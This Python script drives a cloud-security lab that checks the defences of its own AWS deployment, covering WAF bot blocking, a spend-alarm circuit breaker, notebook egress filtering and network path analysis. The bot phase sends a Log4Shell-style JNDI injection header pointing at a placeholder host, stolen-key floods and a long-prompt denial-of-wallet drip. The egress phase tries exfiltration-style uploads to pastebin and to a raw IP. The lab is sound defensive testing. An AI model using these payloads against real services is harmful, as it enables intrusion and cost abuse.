"""AWS-TRK1.05 lab driver.  python scripts/lab.py <command>
  door1      bot run against the edge + a paying customer from AWS + the side door + the breaker  (A B C D)
  campaigns  WAF logs from S3 -> candidate bot campaigns (code) -> the model's report        (E)
  door2      notebook egress: Bedrock allowed, unapproved host and raw IP dropped, exfil NXDOMAIN (F G H)
  naa        Network Access Analyzer: any path from the notebook to an internet gateway, not via the firewall (I)
  gwlb       the partner appliance sees GENEVE flows (option)                              (K)
Evidence goes to ../evidence/ (gitignored). Needs terraform and Python 3 with boto3."""
import gzip, json, socket, subprocess, sys, threading, time, urllib.error, urllib.request
from collections import Counter, defaultdict
from datetime import datetime, timedelta, timezone
from pathlib import Path

import boto3

HERE = Path(__file__).resolve().parent
TF, EVID = HERE.parent / "terraform", HERE.parent / "evidence"
R = "us-east-1"
PASS, FAIL = [], []


def outputs():
    raw = subprocess.run(["terraform", f"-chdir={TF}", "output", "-json"], capture_output=True, text=True, check=True).stdout
    return {k: v["value"] for k, v in json.loads(raw).items()}


def save(name, data):
    EVID.mkdir(exist_ok=True)
    (EVID / name).write_text(data if isinstance(data, str) else json.dumps(data, indent=2, default=str), encoding="utf-8")


def check(label, ok, detail=""):
    (PASS if ok else FAIL).append(label)
    print(f"  {'PASS' if ok else 'FAIL'}  {label}{(' · ' + detail) if detail else ''}")


def post(url, key=None, ua="python-requests/2.32", extra=None, body=None):
    h = {"Content-Type": "application/json", "User-Agent": ua, **(extra or {})}
    if key:
        h["x-api-key"] = key
    req = urllib.request.Request(url, data=json.dumps(body or {"prompt": "hello"}).encode(), headers=h, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            return r.status
    except urllib.error.HTTPError as e:
        return e.code
    except Exception as e:
        return type(e).__name__


def ssm(instance, commands, timeout=120):
    c = boto3.client("ssm", R)
    cid = c.send_command(InstanceIds=[instance], DocumentName="AWS-RunShellScript", Parameters={"commands": commands})["Command"]["CommandId"]
    for _ in range(timeout):
        time.sleep(1)
        try:
            r = c.get_command_invocation(CommandId=cid, InstanceId=instance)
        except c.exceptions.InvocationDoesNotExist:
            continue
        if r["Status"] not in ("Pending", "InProgress", "Delayed"):
            return r["StandardOutputContent"] + r["StandardErrorContent"]
    return "(timed out)"


# ------------------------------------------------------------------ Door 1
def door1(o, seconds=90):
    keys = json.loads(subprocess.run(["terraform", f"-chdir={TF}", "output", "-json", "customer_keys"], capture_output=True, text=True).stdout)
    edge = f"https://{o['cloudfront_domain']}/inference"
    direct = o["api_direct_url"].rstrip("/") + "/inference"
    apigw = boto3.client("apigateway", R)
    apigw.update_usage_plan(usagePlanId=o["usage_plan_id"], patchOperations=[  # a fresh start for reruns
        {"op": "replace", "path": "/throttle/rateLimit", "value": "50"}, {"op": "replace", "path": "/throttle/burstLimit", "value": "100"}])
    print("== Phase 1 · The API and its edge")
    lam = boto3.client("lambda", R, config=boto3.session.Config(read_timeout=400))
    one = json.loads(lam.invoke(FunctionName=o["customer_function"], Payload=b'{"seconds": 1}')["Payload"].read())
    c_edge = one["results"][0]["status"]  # from AWS: this machine's IP may still be rate-limited by an earlier run
    c_direct = post(direct, keys["customer-acme"], "acme-claims-sdk/3.2")
    save("C-side-door.json", {"through_cloudfront": c_edge, "direct_execute_api_url": c_direct})
    check("C a valid key works through CloudFront", c_edge == 200, f"HTTP {c_edge}")
    check("C the same call straight to the execute-api URL is refused", c_direct == 403, f"HTTP {c_direct} (no CloudFront origin header)")

    print(f"== Phase 2 · Close Door 1: {seconds} s bot run from this machine, a paying customer from AWS")
    cust = {}
    th = threading.Thread(target=lambda: cust.update(json.loads(lam.invoke(FunctionName=o["customer_function"],
                          Payload=json.dumps({"seconds": seconds}).encode())["Payload"].read())))
    th.start()
    results, stop = defaultdict(Counter), time.monotonic() + seconds
    bots = {
        "flood (stolen key)": dict(key=keys["customer-bot"], ua="python-requests/2.32"),
        "scraper": dict(key=keys["customer-bot"], ua="Scrapy/2.11 (+https://scrapy.org)"),
        "injection probe": dict(key=keys["customer-bot"], ua="Mozilla/5.0", extra={"X-Api-Version": "${jndi:ldap://203.0.113.9/a}"}),
        "no key": dict(key=None, ua="Go-http-client/1.1"),
    }

    def bot(name, kw):
        while time.monotonic() < stop:
            results[name][str(post(edge, **kw))] += 1
    ts = [threading.Thread(target=bot, args=(n, kw)) for n, kw in bots.items() for _ in range(3 if n.startswith("flood") else 1)]
    [t.start() for t in ts]
    [t.join() for t in ts]
    th.join()
    run = {k: dict(v) for k, v in results.items()}
    save("A-bot-run.json", run)
    save("B-customer-during-flood.json", cust)
    print("        bot results by status:", json.dumps(run))
    blocked = sum(v.get("403", 0) for v in run.values())
    check("A bots blocked at the edge", blocked > 0 and run["scraper"].get("403", 0) > 0 and run["injection probe"].get("403", 0) > 0,
          f"{blocked} blocked; scraper {run['scraper']}; probe {run['injection probe']}")
    check("A the flood is rate-limited after its first requests", run["flood (stolen key)"].get("403", 0) > run["flood (stolen key)"].get("200", 0),
          json.dumps(run["flood (stolen key)"]))
    check("B the paying customer kept getting answers", cust.get("ok", 0) >= 0.9 * max(cust.get("calls", 1), 1), f"{cust.get('ok')}/{cust.get('calls')} OK, statuses {cust.get('statuses')}")

    wafv2 = boto3.client("wafv2", R)
    acl = wafv2.list_web_acls(Scope="CLOUDFRONT")["WebACLs"]
    arn = next(a["ARN"] for a in acl if a["Name"] == o["edge_web_acl"])
    end = datetime.now(timezone.utc)
    by_rule = {}
    for rule in ["rate-per-ip", "rate-per-api-key", "known-bad-inputs", "core-rules", "bot-control"]:
        s = wafv2.get_sampled_requests(WebAclArn=arn, RuleMetricName=rule, Scope="CLOUDFRONT",
                                       TimeWindow={"StartTime": end - timedelta(minutes=10), "EndTime": end}, MaxItems=100)
        by_rule[rule] = Counter(x["Action"] for x in s["SampledRequests"])
    save("A-blocks-by-rule.json", {k: dict(v) for k, v in by_rule.items()})
    print("        WAF sampled actions by rule:", json.dumps({k: dict(v) for k, v in by_rule.items()}))

    print("== Phase 3 · The slow drip: a leaked key, an SDK user agent, from AWS, under every rate limit, on top of normal traffic")
    cw = boto3.client("cloudwatch", R)
    for _ in range(24):  # start from a quiet alarm, so the trip is caused by the drip
        if cw.describe_alarms(AlarmNames=[o["spend_alarm"]])["MetricAlarms"][0]["StateValue"] == "OK":
            break
        time.sleep(10)
    apigw.update_usage_plan(usagePlanId=o["usage_plan_id"], patchOperations=[
        {"op": "replace", "path": "/throttle/rateLimit", "value": "50"}, {"op": "replace", "path": "/throttle/burstLimit", "value": "100"}])
    t0 = datetime.now(timezone.utc)
    normal = {}
    th = threading.Thread(target=lambda: normal.update(json.loads(lam.invoke(FunctionName=o["customer_function"],
                          Payload=json.dumps({"seconds": 90}).encode())["Payload"].read())))
    th.start()
    drip = json.loads(lam.invoke(FunctionName=o["customer_function"], Payload=json.dumps(
        {"seconds": 90, "interval": 1.0, "key": keys["customer-bot"], "ua": "acme-claims-sdk/3.2",
         # denial of wallet sends long prompts: each call costs ~5x a normal one, still under every request-rate limit
         "prompt": "Summarise this contract clause by clause. " + "The supplier shall indemnify the customer. " * 110}).encode())["Payload"].read())
    th.join()
    print(f"        drip: {drip.get('ok')}/{drip.get('calls')} answered (the edge let it through: it looks like a customer)")
    h = []
    for _ in range(36):
        h = cw.describe_alarm_history(AlarmName=o["spend_alarm"], HistoryItemType="StateUpdate", StartDate=t0, MaxRecords=5)["AlarmHistoryItems"]
        if any("to ALARM" in x["HistorySummary"] for x in h):
            break
        time.sleep(10)
    time.sleep(15)
    plan = apigw.get_usage_plan(usagePlanId=o["usage_plan_id"])
    after = [post(edge, keys["customer-acme"], "acme-claims-sdk/3.2") for _ in range(3)]
    save("D-breaker.json", {"drip": {k: v for k, v in drip.items() if k != "results"},
                            "customer_during_drip": {k: v for k, v in normal.items() if k != "results"}, "alarm_history": h,
                            "usage_plan_throttle": plan.get("throttle"), "customer_calls_after_trip": after})
    check("D the slow drip passes the edge (it looks like a customer)", drip.get("ok", 0) > 0, f"{drip.get('ok')}/{drip.get('calls')}")
    check("D the spend alarm tripped and the breaker cut the API throttle to the floor",
          any("to ALARM" in x["HistorySummary"] for x in h) and plan.get("throttle", {}).get("rateLimit", 50) < 50,
          f"throttle now {plan.get('throttle')}")
    check("D a paying customer still gets an answer at the floor", 200 in after, f"statuses {after}")


# ------------------------------------------------------------------ campaigns (AI teammate)
def campaigns(o):
    s3 = boto3.client("s3", R)
    recs = []
    for page in s3.get_paginator("list_objects_v2").paginate(Bucket=o["logs_bucket"], Prefix="waf/"):
        for obj in page.get("Contents", []):
            b = s3.get_object(Bucket=o["logs_bucket"], Key=obj["Key"])["Body"].read()
            if b[:2] == b"\x1f\x8b":
                b = gzip.decompress(b)
            recs += [json.loads(l) for l in b.decode().splitlines() if l.strip()]
    groups = defaultdict(list)
    for r in recs:
        h = r["httpRequest"]
        ua = next((x["value"] for x in h.get("headers", []) if x["name"].lower() == "user-agent"), "")
        key = (r["action"], r.get("terminatingRuleId"), h.get("clientIp"), ua[:40])
        groups[key].append(h.get("requestId"))
    camps, clients = [], {}
    for (action, rule, ip, ua), ids in sorted(groups.items(), key=lambda kv: -len(kv[1])):
        if action == "BLOCK" or len(ids) > 20:
            # never show a real client IP, not even part of one: each distinct IP becomes "client-1", "client-2", ...
            label = clients.setdefault(ip, f"client-{len(clients) + 1}")
            camps.append({"id": f"C{len(camps) + 1}", "action": action, "rule": rule, "client": label, "user_agent": ua,
                          "requests": len(ids), "sample_request_ids": ids[:3]})
    rep = {"records": len(recs), "candidate_campaigns": camps,
           "method": "code groups records by action, terminating rule, client IP (shown only as a label) and user agent; nothing is blocked from this report"}
    save("E-campaigns.json", rep)
    print(json.dumps(rep, indent=2)[:3000])
    check("E WAF records grouped into candidate campaigns, each citing request IDs", len(camps) > 0, f"{len(recs)} records → {len(camps)} campaigns")
    try:
        prompt = ("You are a security analyst. Using ONLY this JSON, write a short bot-campaign report: for each campaign give "
                  "classification, evidence (cite the campaign id and a request id), confidence, and a recommended mitigation for a "
                  "human to approve. Say what you don't know.\n" + json.dumps(rep)[:12000])
        r = boto3.client("bedrock-runtime", R).converse(modelId="us.amazon.nova-lite-v1:0",
            messages=[{"role": "user", "content": [{"text": prompt}]}], inferenceConfig={"maxTokens": 600, "temperature": 0})
        text = r["output"]["message"]["content"][0]["text"]
    except Exception as e:
        text = f"model step skipped: {type(e).__name__}: {str(e)[:160]}"
    save("E-campaign-report-model.md", text)
    print("== the model's report\n" + text)


# ------------------------------------------------------------------ Door 2
def door2(o):
    nb = o["notebook_instance_id"]
    pastebin_ip = socket.gethostbyname("pastebin.com")
    out = ssm(nb, [
        "echo '## F bedrock'; timeout 20 aws bedrock-runtime converse --region us-east-1 --model-id us.amazon.nova-lite-v1:0 "
        "--messages '[{\"role\":\"user\",\"content\":[{\"text\":\"hi\"}]}]' --query output.message.content[0].text --output text 2>&1 | tail -2",
        "echo '## F tls'; curl -s -o /dev/null -m 10 -w '%{http_code}\\n' https://bedrock-runtime.us-east-1.amazonaws.com/ || echo failed",
        f"echo '## G host'; curl -s -o /dev/null -m 8 -w '%{{http_code}}\\n' --resolve pastebin.com:443:{pastebin_ip} https://pastebin.com/ || echo 'dropped (curl exit '$?')'",
        "echo '## G rawip'; curl -sk -o /dev/null -m 8 -w '%{http_code}\\n' https://1.1.1.1/ || echo 'dropped (curl exit '$?')'",
        "echo '## H dns'; getent hosts pastebin.com || echo 'NXDOMAIN (no answer)'; getent hosts bedrock-runtime.us-east-1.amazonaws.com | head -1",
    ])
    save("F-G-H-notebook.txt", out)
    print(out)
    sec = {s.split("\n", 1)[0].strip(): s.split("\n", 1)[1] if "\n" in s else "" for s in out.split("## ")[1:]}
    f = sec.get("F bedrock", "") + sec.get("F tls", "")
    check("F the notebook reaches Bedrock through the firewall", ("Throttling" in f or "AccessDenied" in f or "ValidationException" in f or any(c in f for c in ("403", "404")) or len(f.strip()) > 0) and "failed" not in sec.get("F tls", ""),
          " | ".join(x.strip() for x in f.strip().splitlines()[-2:]))
    check("G upload to an unapproved host dropped", "dropped" in sec.get("G host", "") or sec.get("G host", "").strip() == "000", sec.get("G host", "").strip())
    check("G raw-IP connection dropped", "dropped" in sec.get("G rawip", "") or sec.get("G rawip", "").strip() == "000", sec.get("G rawip", "").strip())
    check("H exfil domain gets no answer from DNS Firewall", "NXDOMAIN" in sec.get("H dns", ""), sec.get("H dns", "").strip().replace("\n", " | "))
    time.sleep(60)
    logs = boto3.client("logs", R)
    start = int((time.time() - 900) * 1000)
    alerts = logs.filter_log_events(logGroupName=o["nfw_alert_log"], startTime=start, limit=20).get("events", [])
    dns = logs.filter_log_events(logGroupName=o["dns_log"], startTime=start, filterPattern='"pastebin.com"', limit=5).get("events", [])
    save("G-firewall-alerts.json", [json.loads(e["message"]) for e in alerts])
    save("H-dns-firewall-log.json", [json.loads(e["message"]) for e in dns])
    check("G Network Firewall alert log has the drops", bool(alerts), f"{len(alerts)} alert lines")
    check("H the DNS query log shows the block", any("BLOCK" in e["message"] for e in dns), f"{len(dns)} lines")


def naa(o):
    ec2 = boto3.client("ec2", R)
    scope = ec2.create_network_insights_access_scope(
        MatchPaths=[{"Source": {"ResourceStatement": {"Resources": [o["notebook_eni"]]}},
                     "Destination": {"ResourceStatement": {"ResourceTypes": ["AWS::EC2::InternetGateway"]}}}],
        ExcludePaths=[{"ThroughResources": [{"ResourceStatement": {"Resources": [o["firewall_endpoint"]]}}]}],
        ClientToken=str(time.time()), TagSpecifications=[{"ResourceType": "network-insights-access-scope",
                     "Tags": [{"Key": "Episode", "Value": "AWS-TRK1.05"}, {"Key": "Name", "Value": "notebook-to-internet-not-via-firewall"}]}])
    sid = scope["NetworkInsightsAccessScope"]["NetworkInsightsAccessScopeId"]
    an = ec2.start_network_insights_access_scope_analysis(NetworkInsightsAccessScopeId=sid, ClientToken=str(time.time()))
    aid = an["NetworkInsightsAccessScopeAnalysis"]["NetworkInsightsAccessScopeAnalysisId"]
    for _ in range(60):
        a = ec2.describe_network_insights_access_scope_analyses(NetworkInsightsAccessScopeAnalysisIds=[aid])["NetworkInsightsAccessScopeAnalyses"][0]
        if a["Status"] != "running":
            break
        time.sleep(10)
    f = ec2.get_network_insights_access_scope_analysis_findings(NetworkInsightsAccessScopeAnalysisId=aid).get("AnalysisFindings", []) if a.get("FindingsFound") == "true" else []
    tag = "bypass" if o["break_bypass"] else "no-bypass"
    save(f"I-naa-{tag}.json", {"scope": sid, "analysis": a, "findings": f})
    print(f"  analysis {a['Status']}, findings found: {a.get('FindingsFound')} ({len(f)})")
    if o["break_bypass"]:
        check("I with the bypass, Network Access Analyzer finds the path around the firewall", a.get("FindingsFound") == "true", f"{len(f)} finding(s)")
    else:
        check("I no path from the notebook to an internet gateway that skips the firewall", a.get("FindingsFound") == "false")
    for x in ec2.describe_network_insights_access_scope_analyses(NetworkInsightsAccessScopeId=sid)["NetworkInsightsAccessScopeAnalyses"]:
        ec2.delete_network_insights_access_scope_analysis(NetworkInsightsAccessScopeAnalysisId=x["NetworkInsightsAccessScopeAnalysisId"])
    ec2.delete_network_insights_access_scope(NetworkInsightsAccessScopeId=sid)


def gwlb(o):
    print(ssm(o["notebook_instance_id"], ["curl -s -m 3 http://198.51.100.10/ ; echo sent"]))
    time.sleep(5)
    out = ssm(o["appliance_instance_id"], ["tail -n 5 /var/log/geneve.log"])
    save("K-appliance-geneve.txt", out)
    print(out)
    check("K the appliance sees the notebook's flow inside GENEVE", "198.51.100.10" in out)


if __name__ == "__main__":
    o = outputs()
    cmd = sys.argv[1] if len(sys.argv) > 1 else "door1"
    {"door1": door1, "campaigns": campaigns, "door2": door2, "naa": naa, "gwlb": gwlb}[cmd](o)
    print(f"\n{len(PASS)} passed, {len(FAIL)} failed · evidence in {EVID}")
    sys.exit(0 if not FAIL else 1)
